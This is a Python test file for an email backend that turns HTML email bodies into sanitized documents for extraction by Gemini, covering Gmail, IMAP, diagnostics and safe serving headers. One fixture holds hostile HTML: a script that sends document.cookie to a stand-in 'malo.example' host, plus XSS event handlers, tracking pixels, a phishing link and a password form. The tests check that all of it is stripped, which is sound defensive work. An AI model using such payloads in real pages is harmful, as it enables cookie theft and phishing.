"""Fase 3: la información del cuerpo HTML del correo como documento extraíble ("Cuerpo del correo").

Casos: correo solo HTML, HTML con imágenes base64, HTML con partes inline cid:, correo con adjunto + HTML (el adjunto
sigue siendo el principal; el cuerpo queda como opción secundaria) y HTML malicioso (nada se ejecuta ni se carga).
Además: Gmail e IMAP, diagnóstico, reglas, lo que se manda a Gemini, el ciclo automático, la extracción manual, el
original guardado, las cabeceras al servirlo y la vista previa del envío a SaveData.
"""

from __future__ import annotations

import base64
import io
import tempfile
import unittest
from datetime import timedelta
from email.message import EmailMessage
from email.utils import make_msgid
from pathlib import Path
from typing import Any
from unittest.mock import patch

from fastapi.testclient import TestClient
from google import genai
from google.genai import types
from PIL import Image

from backend.app import cuerpo_html, main
from backend.app.cuerpo_html import ID_CUERPO, MARCA, MIME_CUERPO, NOMBRE_CUERPO, construir, evaluar_para_listado, partes_para_ia, texto_y_tablas
from backend.app.diagnostico import diagnosticar
from backend.app.filtro_estados import es_documento_extraible
from backend.app.gemini import _call_gemini_sdk
from backend.app.gmail import GmailClient
from backend.app.imap import ClienteImap
from backend.app.reglas_extraccion import leer_documento
from backend.tests.pdf_ficticio import pdf_con_texto
from backend.tests.test_automatico import EMAIL, INICIO
from backend.tests.test_gemini_truncamiento import JSON_COMPLETO, ClienteFalso, gemini_configurado, respuesta
from backend.tests.test_imap import datos as datos_imap
from backend.tests.test_recepcion import BaseRecepcion

TEXTO = "Póliza AUTO-123 a nombre de Ana Pérez, vigencia del 01/11/2026 al 01/11/2027."
TABLA = "<table><tr><th>Concepto</th><th>Importe</th></tr><tr><td>Prima neta</td><td>$1,234.50</td></tr></table>"


def imagen(ancho: int, alto: int, formato: str = "PNG") -> bytes:
    salida = io.BytesIO()
    Image.effect_noise((ancho, alto), 90).convert("RGB").save(salida, formato)
    return salida.getvalue()


def data_uri(datos: bytes, mime: str = "image/png") -> str:
    return f"data:{mime};base64,{base64.b64encode(datos).decode()}"


MALICIOSO = f"""<html><head><style>body{{background:url(https://rastreo.example/fondo.png)}}</style>
<script>fetch('https://malo.example/robar?c='+document.cookie)</script><meta http-equiv="refresh" content="0;url=https://malo.example"></head>
<body onload="alert(1)"><p>{TEXTO}</p>
<a href="javascript:alert(2)">Ver póliza</a> <a href="https://malo.example/phishing">Pagar aquí</a>
<img src="https://rastreo.example/pixel.gif" width="1" height="1"><img src="x" onerror="alert(3)">
<iframe src="https://malo.example"></iframe><form action="https://malo.example"><input name="clave"></form>
<object data="https://malo.example/x.swf"></object><svg onload="alert(4)"><script>alert(5)</script></svg>
<div style="background-image:url('https://rastreo.example/b.png')">{TABLA}</div></body></html>"""


class Construccion(unittest.TestCase):
    def test_correo_solo_html(self) -> None:
        documento = construir(f"<html><body><p>{TEXTO}</p>{TABLA}</body></html>", encabezado={"De": "seguros@aseguradora.test", "Asunto": "Su póliza"})
        assert documento is not None
        self.assertTrue(documento.startswith(MARCA))
        html = documento.decode("utf-8")
        self.assertIn("Content-Security-Policy", html)
        self.assertIn("Póliza AUTO-123", html)
        leido = texto_y_tablas(documento)
        self.assertIn("Concepto | Importe", leido["paginas"][0])
        self.assertIn("Asunto | Su póliza", leido["paginas"][0])
        self.assertIn([["Concepto", "Importe"], ["Prima neta", "$1,234.50"]], leido["tablas"])

    def test_sin_informacion_util_no_es_documento(self) -> None:
        self.assertIsNone(construir("<p>Hola, saludos.</p>"))
        self.assertIsNone(construir(f"<p>Hola</p><img src='{data_uri(imagen(40, 40))}'>"))  # solo un logo chico
        self.assertFalse(evaluar_para_listado("<p>Hola, saludos.</p>"))
        self.assertTrue(evaluar_para_listado(f"<p>{TEXTO}</p>"))

    def test_html_con_imagenes_base64(self) -> None:
        grande, logo = imagen(300, 200), imagen(30, 30)
        documento = construir(f"<p>Adjuntamos su recibo.</p><img src='{data_uri(grande)}' alt='recibo'><img src='{data_uri(logo)}' alt='logo'>")
        assert documento is not None
        html = documento.decode("utf-8")
        self.assertEqual(html.count("<img"), 1)
        self.assertIn('alt="recibo"', html)
        self.assertNotIn('alt="logo"', html)
        self.assertTrue(evaluar_para_listado(f"<img src='{data_uri(grande)}'>"))
        texto, imagenes = partes_para_ia(documento)
        self.assertIn("Adjuntamos su recibo.", texto)
        self.assertEqual([mime for _, mime in imagenes], ["image/png"])
        self.assertEqual(imagenes[0][0], grande)

    def test_html_con_cid(self) -> None:
        foto = imagen(200, 120, "JPEG")
        documento = construir("<p>Su estado de cuenta:</p><img src='cid:estado@aseguradora'>", {"<Estado@Aseguradora>": (foto, "image/jpeg")})
        assert documento is not None
        self.assertIn(data_uri(foto, "image/jpeg"), documento.decode("utf-8"))
        self.assertNotIn("cid:", documento.decode("utf-8"))
        # Un cid que no está en el mensaje no deja rastro.
        self.assertNotIn("<img", (construir(f"<p>{TEXTO}</p><img src='cid:no-existe'>") or b"").decode("utf-8"))

    def test_html_malicioso_no_ejecuta_ni_carga_nada(self) -> None:
        documento = construir(MALICIOSO)
        assert documento is not None
        html = documento.decode("utf-8").lower()
        for prohibido in ("<script", "onload", "onerror", "javascript:", "<iframe", "<form", "<input", "<object", "<svg", "http-equiv=\"refresh\"",
                          "https://", "http://", "url(", "href=", "document.cookie"):
            self.assertNotIn(prohibido, html.split("</style>", 1)[1], prohibido)  # después del <style> propio
        self.assertIn("póliza auto-123", html)
        self.assertIn("ver póliza", html)  # el texto del enlace queda, el enlace no
        texto, imagenes = partes_para_ia(documento)
        self.assertNotIn("<", texto.split("\n", 2)[2])
        self.assertEqual(imagenes, [])

    def test_limites_de_imagenes(self) -> None:
        muchas = "".join(f"<img src='{data_uri(imagen(100, 100 + i))}'>" for i in range(12))
        documento = construir(muchas)
        assert documento is not None
        self.assertEqual(documento.decode("utf-8").count("<img"), cuerpo_html.MAX_IMAGENES)
        with patch.object(cuerpo_html, "MAX_BYTES_IMAGENES", len(imagen(100, 100)) + 10):
            self.assertEqual((construir(muchas) or b"").decode("utf-8").count("<img"), 1)

    def test_gif_se_convierte_a_png_para_la_ia(self) -> None:
        documento = construir(f"<img src='{data_uri(imagen(120, 120, 'GIF'), 'image/gif')}'>")
        assert documento is not None
        _, imagenes = partes_para_ia(documento)
        self.assertEqual([mime for _, mime in imagenes], ["image/png"])

    def test_diagnostico_y_reglas(self) -> None:
        documento = construir(f"<p>{TEXTO}</p>{TABLA}")
        assert documento is not None
        diagnostico = diagnosticar(documento, MIME_CUERPO, NOMBRE_CUERPO)
        self.assertEqual((diagnostico["codigo"], diagnostico["formato"], diagnostico["mime"], diagnostico["extension"]), ("ok", "html", "text/html", ".html"))
        # Un .html adjunto cualquiera (sin la marca) sigue sin ser documento.
        self.assertEqual(diagnosticar(b"<html><body>hola</body></html>", "text/html", "pagina.html")["codigo"], "formato_no_soportado")
        leido = leer_documento(documento, MIME_CUERPO, usar_ocr=False)
        self.assertIn("Prima neta | $1,234.50", leido["paginas"][0])

    def test_gemini_recibe_texto_e_imagenes_nunca_el_html(self) -> None:
        foto = imagen(200, 150)
        documento = construir(f"<p>{TEXTO}</p>{TABLA}<img src='{data_uri(foto)}'><script>alert(1)</script>")
        assert documento is not None
        cliente = ClienteFalso(respuesta(JSON_COMPLETO, types.FinishReason.STOP))
        with patch.object(genai, "Client", return_value=cliente):
            _call_gemini_sdk("k", "m", documento, MIME_CUERPO, NOMBRE_CUERPO)
        contenido = cliente.llamadas[0]["contents"]
        texto = contenido[0].text
        self.assertIn("Prima neta | $1,234.50", texto)
        self.assertNotIn("<", texto.split("\n", 2)[2])
        self.assertEqual(contenido[1].inline_data.mime_type, "image/png")
        self.assertEqual(contenido[1].inline_data.data, foto)
        self.assertIsInstance(contenido[-1], str)  # el prompt


# --- Gmail -------------------------------------------------------------------------------------------

def _b64(datos: bytes) -> str:
    return base64.urlsafe_b64encode(datos).decode()


def parte_html(html: str, part_id: str = "0.1") -> dict[str, Any]:
    return {"partId": part_id, "mimeType": "text/html", "filename": "", "headers": [{"name": "Content-Type", "value": "text/html; charset=utf-8"}],
            "body": {"size": len(html.encode()), "data": _b64(html.encode())}}


def parte_inline(cid: str, datos: bytes, part_id: str, nombre: str = "imagen.png") -> dict[str, Any]:
    return {"partId": part_id, "mimeType": "image/png", "filename": nombre, "headers": [{"name": "Content-ID", "value": f"<{cid}>"},
            {"name": "Content-Disposition", "value": f"inline; filename={nombre}"}], "body": {"size": len(datos), "attachmentId": f"att-{part_id}"}}


def parte_pdf(part_id: str = "2") -> dict[str, Any]:
    return {"partId": part_id, "mimeType": "application/pdf", "filename": "poliza.pdf", "headers": [{"name": "Content-Disposition", "value": "attachment"}],
            "body": {"size": 1000, "attachmentId": "att-pdf"}}


def mensaje_gmail(*partes: dict[str, Any]) -> dict[str, Any]:
    return {"id": "m1", "threadId": "t", "snippet": "", "labelIds": ["INBOX"], "internalDate": "1764000000000",
            "payload": {"mimeType": "multipart/mixed", "headers": [{"name": "From", "value": "Seguros <seguros@aseguradora.test>"},
                                                                  {"name": "Subject", "value": "Su póliza"}], "parts": list(partes)}}


class _Pedido:
    def __init__(self, valor: dict[str, Any]) -> None:
        self.valor = valor

    def execute(self, **_kwargs: Any) -> dict[str, Any]:
        return self.valor


class ServicioGmailFalso:
    """Lo mínimo de ``users().messages()`` y ``attachments()`` que usa GmailClient."""

    def __init__(self, crudo: dict[str, Any], adjuntos: dict[str, bytes]) -> None:
        self.crudo, self.adjuntos = crudo, adjuntos
        self.descargados: list[str] = []

    def users(self) -> "ServicioGmailFalso":
        return self

    def messages(self) -> "ServicioGmailFalso":
        return self

    def attachments(self) -> "ServicioGmailFalso":
        return self

    def get(self, *, userId: str, messageId: str | None = None, id: str, format: str | None = None) -> _Pedido:  # noqa: A002, N803
        if messageId is None:
            return _Pedido(self.crudo)
        self.descargados.append(id)
        return _Pedido({"data": _b64(self.adjuntos[id])})


class Gmail(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.cliente = GmailClient(token_path=Path(self.tmp.name, "token.json"))

    def listar(self, crudo: dict[str, Any]) -> list[dict[str, Any]]:
        return self.cliente._serialize_message(crudo)["attachments"]

    def test_solo_html_lista_el_cuerpo_como_principal(self) -> None:
        adjuntos = self.listar(mensaje_gmail(parte_html(f"<p>{TEXTO}</p>")))
        self.assertEqual([(a["id"], a["partId"], a["mimeType"], a["filename"], a["secundario"]) for a in adjuntos],
                         [(ID_CUERPO, ID_CUERPO, "text/html", NOMBRE_CUERPO, False)])
        self.assertTrue(es_documento_extraible(adjuntos[0]))

    def test_adjunto_y_html_el_adjunto_es_el_principal(self) -> None:
        adjuntos = self.listar(mensaje_gmail(parte_html(f"<p>{TEXTO}</p>"), parte_pdf()))
        self.assertEqual([a["filename"] for a in adjuntos], ["poliza.pdf", NOMBRE_CUERPO])
        self.assertTrue(adjuntos[1]["secundario"])

    def test_html_sin_informacion_util_no_se_lista(self) -> None:
        self.assertEqual(self.listar(mensaje_gmail(parte_html("<p>Saludos.</p>"), parte_pdf())), [self.listar(mensaje_gmail(parte_pdf()))[0]])

    def test_cid_la_imagen_inline_es_parte_del_cuerpo_y_se_arma_al_pedirla(self) -> None:
        foto = imagen(200, 120)
        crudo = mensaje_gmail(parte_html("<p>Su estado:</p><img src='cid:foto@x'>"), parte_inline("foto@x", foto, "3"))
        adjuntos = self.listar(crudo)
        self.assertEqual([a["id"] for a in adjuntos], [ID_CUERPO])  # la imagen inline no se lista suelta
        servicio = ServicioGmailFalso(crudo, {"att-3": foto})
        with patch.object(GmailClient, "service", return_value=servicio):
            documento, mime, nombre = self.cliente.attachment("m1", ID_CUERPO)
            self.assertEqual(self.cliente.attachment("m1", ID_CUERPO)[0], documento)  # en caché
        self.assertEqual((mime, nombre), (MIME_CUERPO, NOMBRE_CUERPO))
        self.assertIn(data_uri(foto), documento.decode("utf-8"))
        self.assertIn("seguros@aseguradora.test", documento.decode("utf-8"))
        self.assertEqual(servicio.descargados, ["att-3"])


# --- IMAP --------------------------------------------------------------------------------------------

def correo_imap(html: str, *, inline: tuple[str, bytes] | None = None, pdf: bytes | None = None) -> bytes:
    mensaje = EmailMessage()
    mensaje["From"] = "seguros@aseguradora.test"
    mensaje["Subject"] = "Su póliza"
    mensaje["Date"] = "Thu, 26 Nov 2026 10:00:00 -0600"
    mensaje["Message-ID"] = make_msgid()
    mensaje.set_content("Version en texto.")
    mensaje.add_alternative(html, subtype="html")
    if inline:
        mensaje.get_payload()[1].add_related(inline[1], maintype="image", subtype="png", cid=f"<{inline[0]}>")
    if pdf:
        mensaje.add_attachment(pdf, maintype="application", subtype="pdf", filename="poliza.pdf")
    return bytes(mensaje)


class Imap(unittest.TestCase):
    ID = "imap1.777.5"

    def cliente(self, crudo: bytes) -> ClienteImap:
        cliente = ClienteImap(datos_imap())
        cliente._cache[self.ID] = crudo
        return cliente

    def test_solo_html_y_html_con_cid(self) -> None:
        foto = imagen(200, 120)
        cliente = self.cliente(correo_imap("<p>Su estado:</p><img src='cid:foto@x'>", inline=("foto@x", foto)))
        adjuntos = cliente.get_message(self.ID)["attachments"]
        self.assertEqual([(a["id"], a["secundario"]) for a in adjuntos], [(ID_CUERPO, False)])
        documento, mime, nombre = cliente.attachment(self.ID, ID_CUERPO)
        self.assertEqual((mime, nombre), (MIME_CUERPO, NOMBRE_CUERPO))
        self.assertIn(data_uri(foto), documento.decode("utf-8"))

    def test_adjunto_y_html(self) -> None:
        cliente = self.cliente(correo_imap(f"<p>{TEXTO}</p>", pdf=pdf_con_texto()))
        adjuntos = cliente.get_message(self.ID)["attachments"]
        self.assertEqual([a["filename"] for a in adjuntos], ["poliza.pdf", NOMBRE_CUERPO])
        self.assertTrue(adjuntos[1]["secundario"])

    def test_html_malicioso(self) -> None:
        cliente = self.cliente(correo_imap(MALICIOSO))
        documento, _, _ = cliente.attachment(self.ID, ID_CUERPO)
        cuerpo = documento.decode("utf-8").lower().split("</style>", 1)[1]
        self.assertNotIn("<script", cuerpo)
        self.assertNotIn("https://", cuerpo)

    def test_adjunto_html_que_imita_la_marca_no_pasa_por_cuerpo_limpio(self) -> None:
        falso = MARCA + b"<img src='https://rastreo.test/p.gif'><script>alert(1)</script>"
        mensaje = EmailMessage()
        mensaje["From"] = "x@y.test"
        mensaje["Subject"] = "Falso"
        mensaje["Message-ID"] = make_msgid()
        mensaje.set_content("Hola.")
        mensaje.add_attachment(falso, maintype="text", subtype="html", filename="cuerpo.html")
        cliente = self.cliente(bytes(mensaje))
        adjunto = next(a for a in cliente.get_message(self.ID)["attachments"] if a["filename"] == "cuerpo.html")
        documento, _, _ = cliente.attachment(self.ID, adjunto["id"])
        self.assertFalse(cuerpo_html.es_cuerpo(documento))
        self.assertEqual(diagnosticar(documento, "text/html", "cuerpo.html")["codigo"], "formato_no_soportado")


# --- Ciclo automático ----------------------------------------------------------------------------------

class CicloAutomaticoConCuerpo(BaseRecepcion):
    def correo(self, message_id: str, *, con_pdf: bool) -> None:
        documento = construir(f"<p>{TEXTO}</p>{TABLA}")
        assert documento is not None
        self.gmail.archivos[ID_CUERPO] = (documento, MIME_CUERPO, NOMBRE_CUERPO)
        adjuntos = []
        if con_pdf:
            self.gmail.archivos["a1"] = (pdf_con_texto(), "application/pdf", "poliza.pdf")
            adjuntos.append({"id": "a1", "filename": "poliza.pdf", "mimeType": "application/pdf", "size": 1, "partId": "1"})
        adjuntos.append(cuerpo_html.entrada_listado(secundario=con_pdf))
        self.gmail.agregar(message_id, INICIO + timedelta(minutes=5), adjuntos=adjuntos)

    def test_solo_html_se_extrae_y_guarda_el_original_html(self) -> None:
        self.correo("m1", con_pdf=False)
        resumen = self.extractor.ejecutar_ciclo()
        self.assertEqual(resumen["extraidos"], 1)
        registro = self.recepcion.documentos.obtener(EMAIL, "m1", ID_CUERPO)
        self.assertEqual((registro["diagnostico"]["codigo"], registro["mime"]), ("ok", "text/html"))
        self.assertTrue(registro["ruta"].endswith(".html"))
        self.assertTrue(self.recepcion.originales.leer(registro["ruta"]).startswith(MARCA))
        self.assertEqual(self.estado_adjunto("m1", ID_CUERPO)["estado"], "extraido")

    def test_adjunto_y_html_solo_se_extrae_el_adjunto(self) -> None:
        self.correo("m1", con_pdf=True)
        resumen = self.extractor.ejecutar_ciclo()
        self.assertEqual(resumen["extraidos"], 1)
        self.assertEqual(self.estado_adjunto("m1", "1")["estado"], "extraido")
        self.assertEqual(self.estado_adjunto("m1", ID_CUERPO), {})
        self.assertIsNone(self.recepcion.documentos.obtener(EMAIL, "m1", ID_CUERPO))


# --- API: extracción manual, original, cabeceras y SaveData ---------------------------------------------

class GmailDeUnCuerpo:
    def __init__(self, documento: bytes) -> None:
        self.documento = documento

    def profile(self) -> dict[str, Any]:
        return {"email": "a@example.com"}

    def get_message(self, message_id: str) -> dict[str, Any]:
        return {"id": message_id, "subject": "Su póliza", "receivedAt": INICIO.isoformat(), "attachments": [cuerpo_html.entrada_listado(secundario=False)]}

    def attachment(self, message_id: str, attachment_id: str) -> tuple[bytes, str, str]:
        assert attachment_id == ID_CUERPO
        return self.documento, MIME_CUERPO, NOMBRE_CUERPO


class Api(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        documento = construir(f"<p>{TEXTO}</p>{TABLA}<img src='{data_uri(imagen(200, 150))}'>")
        assert documento is not None
        self.documento = documento
        self.parches = [patch.object(main, "gmail", GmailDeUnCuerpo(documento)), patch.object(main, "gemini", gemini_configurado(self.tmp.name)),
                        patch.object(genai, "Client", return_value=ClienteFalso(respuesta(JSON_COMPLETO, types.FinishReason.STOP)))]
        for parche in self.parches:
            parche.start()
            self.addCleanup(parche.stop)
        self.api = TestClient(main.app)

    def test_descarga_con_cabeceras_seguras(self) -> None:
        respuesta_http = self.api.get(f"/api/gmail/messages/m1/attachments/{ID_CUERPO}")
        self.assertEqual(respuesta_http.status_code, 200)
        self.assertTrue(respuesta_http.headers["content-type"].startswith("text/html"))
        self.assertIn("sandbox", respuesta_http.headers["content-security-policy"])
        self.assertIn("default-src 'none'", respuesta_http.headers["content-security-policy"])
        self.assertEqual(respuesta_http.headers["x-content-type-options"], "nosniff")
        self.assertEqual(respuesta_http.content, self.documento)

    def test_extraccion_manual_guarda_el_original_y_se_sirve_seguro(self) -> None:
        extraido = self.api.post("/api/gemini/extract", json={"messageId": "m1", "attachmentId": ID_CUERPO, "partId": ID_CUERPO, "filename": NOMBRE_CUERPO})
        self.assertEqual(extraido.status_code, 200, extraido.text)
        self.assertEqual(extraido.json()["resumen"]["saldo_final"], "90.00")
        original = self.api.get(f"/api/documentos/m1/{ID_CUERPO}/original")
        self.assertEqual(original.status_code, 200, original.text)
        self.assertEqual(original.content, self.documento)
        self.assertIn("sandbox", original.headers["content-security-policy"])

    def test_guardado_y_vista_previa_del_envio_igual_que_un_adjunto(self) -> None:
        from backend.tests.test_savedata import RESUMEN as resumen, TRANSACCIONES as transacciones

        from backend.app.savedata import ServicioEnvio

        with tempfile.TemporaryDirectory() as directorio:
            almacen = main.AlmacenExtracciones(Path(directorio, "extracciones"))
            parches = [patch.object(main, "almacen", almacen), patch.object(main, "envios", ServicioEnvio(almacen, lambda: "http://127.0.0.1:9/savedata", timeout=5))]
            for parche in parches:
                parche.start()
                self.addCleanup(parche.stop)
            guardado = self.api.put(f"/api/extracciones/m1/{ID_CUERPO}", json={"version_base": None, "estado": "revisado", "confirmar_problemas": True,
                                                                                 "resumen": resumen, "transacciones": transacciones, "filename": NOMBRE_CUERPO})
            self.assertEqual(guardado.status_code, 200, guardado.text)
            vista = self.api.post(f"/api/extracciones/m1/{ID_CUERPO}/enviar/vista-previa", json={"sucursal": 3102, "articulo": "10000453"})
            self.assertEqual(vista.status_code, 200, vista.text)
            self.assertEqual(vista.json()["interno"]["Archivo"], NOMBRE_CUERPO)


if __name__ == "__main__":
    unittest.main()
